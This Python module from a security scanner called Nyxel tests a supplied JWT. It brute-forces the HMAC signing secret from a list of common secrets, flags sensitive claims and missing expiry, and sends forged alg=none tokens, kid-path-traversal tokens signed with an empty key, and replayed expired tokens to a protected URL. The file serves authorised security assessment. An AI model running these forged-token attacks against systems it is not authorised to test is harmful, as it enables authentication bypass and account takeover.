"""
JWT (JSON Web Token) Security Tester Module for Nyxel.

Requires an operator-supplied token to test — config["jwt_token"], or one
auto-detected from config["session_cookie"] if it's JWT-shaped. There's no
way to discover "the app's JWT" generically the way a crawler discovers
pages; which cookie/header carries a token, and how it's meant to be sent
back, varies per app. This mirrors how --secondary-session-cookie and
--protected-url already work in this codebase: an explicit, documented input
for a check that needs one, not a guess.

Implements, in order of how self-contained each check is:

  1. Weak/common HMAC secret brute force (HS256/384/512 tokens). Fully
     self-contained — needs only the token itself, no server interaction —
     and a CONFIRMED finding when it hits: if a common secret's HMAC
     matches the token's actual signature, that secret IS the app's signing
     key, full stop.

  2. Sensitive data / missing-expiry checks on the decoded payload. JWTs are
     base64, NOT encrypted — anyone holding a token can read every claim in
     it. Flags payloads containing what look like credentials/PII, and
     tokens with no "exp" claim (never expires, so a single leaked token is
     valid forever).

  3. alg=none signature-bypass, and kid-header path-traversal-to-/dev/null
     (a known real technique: some JWT libraries read the verification key
     from wherever `kid` points, and /dev/null reads back empty, which is a
     valid — if trivial — HMAC secret). Both need config["protected_url"] to
     confirm the forged token was actually ACCEPTED, not just successfully
     constructed; each is skipped with an honest reason if protected_url or
     the required header (kid) isn't available. Before trusting any forged
     token's acceptance, a garbage-token baseline is checked first — if
     protected_url accepts random garbage too, it isn't validating JWTs at
     all, and reporting forged-token acceptance on top of that would be
     misleading (a different, more basic bug, not proof alg=none works).

  4. Expired-token replay: only meaningful (and only run) when the supplied
     token's own "exp" claim is already in the past — there is no way to
     fast-forward a server's clock to test a not-yet-expired token's future
     expiry from outside, same constraint session_auditor.py documents for
     its own idle-timeout check.

Deliberately NOT implemented: RS256->HS256 algorithm-confusion via a
discovered JWKS endpoint. Doing this correctly needs exact PEM
reconstruction from the JWKS key material and adds a real dependency
surface for a technique that's meaningfully rarer in practice than the
above — flagged here honestly as a gap rather than shipped half-working.
"""

import sys
import os
import re
import json
import time
import base64
import hmac
import hashlib
import requests
import urllib3
urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

sys.path.append(os.path.dirname(os.path.dirname(os.path.abspath(__file__))))
from modules.base import BaseModule


JWT_SHAPE = re.compile(r'^[A-Za-z0-9_-]+\.[A-Za-z0-9_-]+\.[A-Za-z0-9_-]*$')

# A curated list of secrets that show up over and over in real JWT-secret
# leaks and misconfigurations (default values from tutorials/boilerplate
# that never got changed) — not a general password wordlist, which targets
# a different threat model (human-chosen login passwords).
COMMON_JWT_SECRETS = [
    "secret", "Secret123", "password", "123456", "jwt_secret", "jwtsecret",
    "your-256-bit-secret", "your-secret-key", "this-is-a-secret", "changeme",
    "supersecret", "secretkey", "secret_key", "mysecret", "test", "testing",
    "admin", "key", "apikey", "api_secret", "access_secret", "refresh_secret",
    "django-insecure", "default", "qwerty", "letmein", "", "12345678",
    "SECRET", "JWT_SECRET", "shhh", "s3cr3t", "topsecret", "signingkey",
    "jwt-secret-key", "keyboard cat", "correcthorsebatterystaple",
]

SENSITIVE_PAYLOAD_KEYS = re.compile(
    r"password|passwd|secret|ssn|social_security|credit_card|card_number|"
    r"cvv|api_key|private_key|bank_account", re.IGNORECASE
)


def _b64url_decode(segment: str) -> bytes:
    padded = segment + "=" * (-len(segment) % 4)
    return base64.urlsafe_b64decode(padded)


def _b64url_encode(data: bytes) -> str:
    return base64.urlsafe_b64encode(data).rstrip(b"=").decode()


def _sign_hs(header_b64: str, payload_b64: str, secret: str, alg: str) -> str:
    digestmod = {"HS256": hashlib.sha256, "HS384": hashlib.sha384, "HS512": hashlib.sha512}[alg]
    msg = f"{header_b64}.{payload_b64}".encode()
    key = secret.encode() if isinstance(secret, str) else secret
    return _b64url_encode(hmac.new(key, msg, digestmod).digest())


def find_jwt_in_string(s: str):
    """Scans a cookie-string-like blob for the first JWT-shaped token."""
    for chunk in re.split(r"[;\s]+", s or ""):
        chunk = chunk.strip()
        if "=" in chunk:
            chunk = chunk.split("=", 1)[1]
        if JWT_SHAPE.match(chunk) and chunk.count(".") == 2:
            parts = chunk.split(".")
            if len(parts) == 3 and len(parts[0]) > 4:
                try:
                    header = json.loads(_b64url_decode(parts[0]))
                    if "alg" in header:
                        return chunk
                except Exception:
                    continue
    return None


class JWTTesterModule(BaseModule):
    """
    Module: JWT Security Tester.
    Tests a supplied (or auto-detected) JWT for weak signing secrets,
    alg=none bypass, kid header abuse, and payload/expiry hygiene.
    """

    def __init__(self, target: str, config: dict):
        super().__init__(target, config)
        self.req_timeout = self.config.get("jwt_timeout", 8)
        self.protected_url = self.config.get("protected_url", "")
        self.jwt_cookie_name = self.config.get("jwt_cookie_name", "")
        self.session = self.get_http_session()

        self.token = self.config.get("jwt_token", "") or find_jwt_in_string(self.config.get("session_cookie", ""))
        self.header = {}
        self.payload = {}
        self.header_b64 = self.payload_b64 = self.sig_b64 = ""
        if self.token and self.token.count(".") == 2:
            try:
                self.header_b64, self.payload_b64, self.sig_b64 = self.token.split(".")
                self.header = json.loads(_b64url_decode(self.header_b64))
                self.payload = json.loads(_b64url_decode(self.payload_b64))
            except Exception:
                self.token = None

    @property
    def display_name(self):
        return "JWT Tester"

    def _send_token(self, token: str):
        """Sends `token` to protected_url the way the operator configured
        (a named cookie, or the default Authorization: Bearer header)."""
        if self.jwt_cookie_name:
            return self.session.get(
                self.protected_url, timeout=self.req_timeout, verify=False,
                allow_redirects=False, cookies={self.jwt_cookie_name: token},
            )
        return self.session.get(
            self.protected_url, timeout=self.req_timeout, verify=False,
            allow_redirects=False, headers={"Authorization": f"Bearer {token}"},
        )

    def _garbage_baseline_accepted(self):
        try:
            resp = self._send_token("garbage.not.a.real.token")
            return resp.status_code in (200, 204)
        except requests.RequestException:
            return False

    def test_weak_secret(self):
        alg = (self.header.get("alg") or "").upper()
        if alg not in ("HS256", "HS384", "HS512"):
            return {"tested": False, "message": f"Skipped: token uses '{alg or 'unknown'}' — "
                                                 f"weak-secret brute force only applies to HMAC (HSxxx) algorithms."}
        for secret in COMMON_JWT_SECRETS:
            candidate = _sign_hs(self.header_b64, self.payload_b64, secret, alg)
            if hmac.compare_digest(candidate, self.sig_b64):
                req_data = {"url": self.target, "method": "N/A (offline signature check)"}
                self.log_poc_event(
                    "JWT_Weak_Secret", req_data,
                    f"JWT signing secret cracked via common-secret list: '{secret}' — attacker can now "
                    f"forge arbitrary valid tokens for this application",
                    severity="Critical"
                )
                return {"tested": True, "vulnerable": True, "secret": secret,
                        "message": f"Signing secret is a common/default value: '{secret}'."}
        return {"tested": True, "vulnerable": False,
                "message": f"None of {len(COMMON_JWT_SECRETS)} common secrets matched the token's signature."}

    def _walk_keys(self, obj):
        """Yields every key in a nested dict/list structure -- JWT claims
        are usually flat, but a payload embedding a nested object (e.g.
        {"user": {"password": ...}}) would otherwise hide a sensitive key
        from a top-level-only scan."""
        if isinstance(obj, dict):
            for k, v in obj.items():
                yield k
                yield from self._walk_keys(v)
        elif isinstance(obj, list):
            for item in obj:
                yield from self._walk_keys(item)

    def test_payload_hygiene(self):
        findings = {}
        sensitive_keys = sorted(set(
            k for k in self._walk_keys(self.payload) if SENSITIVE_PAYLOAD_KEYS.search(k)
        ))
        if sensitive_keys:
            findings["sensitive_claims"] = sensitive_keys
            self.log_poc_event(
                "JWT_Sensitive_Payload_Data", {"url": self.target, "method": "N/A"},
                f"JWT payload contains sensitive-looking claim(s) ({', '.join(sensitive_keys)}) — "
                f"JWTs are base64-encoded, NOT encrypted; anyone holding the token can read these",
                severity="Low"
            )
        if "exp" not in self.payload:
            findings["no_expiry"] = True
            self.log_poc_event(
                "JWT_No_Expiry", {"url": self.target, "method": "N/A"},
                "JWT has no 'exp' claim — a single leaked/stolen token remains valid forever",
                severity="Low"
            )
        return findings

    def test_alg_none(self):
        if not self.protected_url:
            return {"tested": False, "message": "Skipped: config['protected_url'] not supplied."}
        if self._garbage_baseline_accepted():
            return {"tested": False, "message": "Skipped: protected_url accepts a garbage token too — "
                                                 "it isn't validating JWTs at all, so forged-token "
                                                 "acceptance here wouldn't prove alg=none specifically."}
        for none_variant in ("none", "None", "NONE", "nOnE"):
            forged_header = dict(self.header)
            forged_header["alg"] = none_variant
            h_b64 = _b64url_encode(json.dumps(forged_header, separators=(",", ":")).encode())
            forged_token = f"{h_b64}.{self.payload_b64}."
            try:
                resp = self._send_token(forged_token)
            except requests.RequestException:
                continue
            if resp.status_code in (200, 204):
                self.log_poc_event(
                    "JWT_Alg_None_Bypass", {"url": self.protected_url, "method": "GET", "headers": {"Authorization": f"Bearer {forged_token}"}},
                    f"Server accepted a JWT with alg='{none_variant}' and an empty signature — "
                    f"complete authentication bypass, attacker can forge any claim",
                    severity="Critical"
                )
                return {"tested": True, "vulnerable": True, "alg_variant": none_variant}
        return {"tested": True, "vulnerable": False}

    def test_kid_null_byte(self):
        if not self.protected_url:
            return {"tested": False, "message": "Skipped: config['protected_url'] not supplied."}
        if "kid" not in self.header:
            return {"tested": False, "message": "Skipped: token has no 'kid' header to target."}
        if self._garbage_baseline_accepted():
            return {"tested": False, "message": "Skipped: protected_url accepts a garbage token too."}

        alg = (self.header.get("alg") or "HS256").upper()
        if alg not in ("HS256", "HS384", "HS512"):
            alg = "HS256"  # forging still tests whether `kid` is trusted at all
        for traversal_target in ("/dev/null", "../../../../../../dev/null"):
            forged_header = dict(self.header)
            forged_header["kid"] = traversal_target
            forged_header["alg"] = alg
            h_b64 = _b64url_encode(json.dumps(forged_header, separators=(",", ":")).encode())
            # /dev/null reads back as empty bytes -- sign with an empty secret,
            # betting the server does exactly that when it resolves `kid`.
            sig = _sign_hs(h_b64, self.payload_b64, "", alg)
            forged_token = f"{h_b64}.{self.payload_b64}.{sig}"
            try:
                resp = self._send_token(forged_token)
            except requests.RequestException:
                continue
            if resp.status_code in (200, 204):
                self.log_poc_event(
                    "JWT_Kid_Null_Byte_Bypass", {"url": self.protected_url, "method": "GET", "headers": {"Authorization": f"Bearer {forged_token}"}},
                    f"Server accepted a JWT with kid='{traversal_target}' signed with an empty secret — "
                    f"the verification key lookup trusts the 'kid' header and resolves it to a "
                    f"world-readable empty file",
                    severity="Critical"
                )
                return {"tested": True, "vulnerable": True, "kid_payload": traversal_target}
        return {"tested": True, "vulnerable": False}

    def test_expired_replay(self):
        exp = self.payload.get("exp")
        if exp is None:
            return {"tested": False, "message": "Skipped: token has no 'exp' claim to test against."}
        if not self.protected_url:
            return {"tested": False, "message": "Skipped: config['protected_url'] not supplied."}
        try:
            if float(exp) > time.time():
                return {"tested": False, "message": "Skipped: token is not yet expired (there's no way to "
                                                      "fast-forward the server's clock to test this from outside)."}
        except (TypeError, ValueError):
            return {"tested": False, "message": "Skipped: 'exp' claim isn't a valid timestamp."}

        try:
            resp = self._send_token(self.token)
        except requests.RequestException as e:
            return {"tested": False, "message": f"Connection error: {e}"}
        if resp.status_code in (200, 204):
            self.log_poc_event(
                "JWT_Expired_Token_Accepted", {"url": self.protected_url, "method": "GET"},
                f"Server accepted a JWT whose 'exp' claim ({exp}) is already in the past — "
                f"expiry isn't actually enforced",
                severity="High"
            )
            return {"tested": True, "vulnerable": True}
        return {"tested": True, "vulnerable": False}

    def run(self):
        print(f"    [JWT Tester] Starting JWT security tests on {self.target}...")

        results = {"summary": ""}

        if not self.token:
            results["summary"] = ("No JWT to test — supply one via config['jwt_token'], or it's "
                                   "auto-detected from config['session_cookie'] if JWT-shaped.")
            results["vulnerable"] = False
            self.session.close()
            self.results = results
            return self.results

        results["header"] = self.header
        results["weak_secret"] = self.test_weak_secret()
        results["payload_hygiene"] = self.test_payload_hygiene()
        results["alg_none"] = self.test_alg_none()
        results["kid_null_byte"] = self.test_kid_null_byte()
        results["expired_replay"] = self.test_expired_replay()

        vulnerable = any([
            results["weak_secret"].get("vulnerable"),
            results["alg_none"].get("vulnerable"),
            results["kid_null_byte"].get("vulnerable"),
            results["expired_replay"].get("vulnerable"),
        ])
        results["vulnerable"] = vulnerable
        results["summary"] = "JWT vulnerabilities found" if vulnerable else "No confirmed JWT vulnerabilities detected"

        self.session.close()
        self.results = results
        return self.results
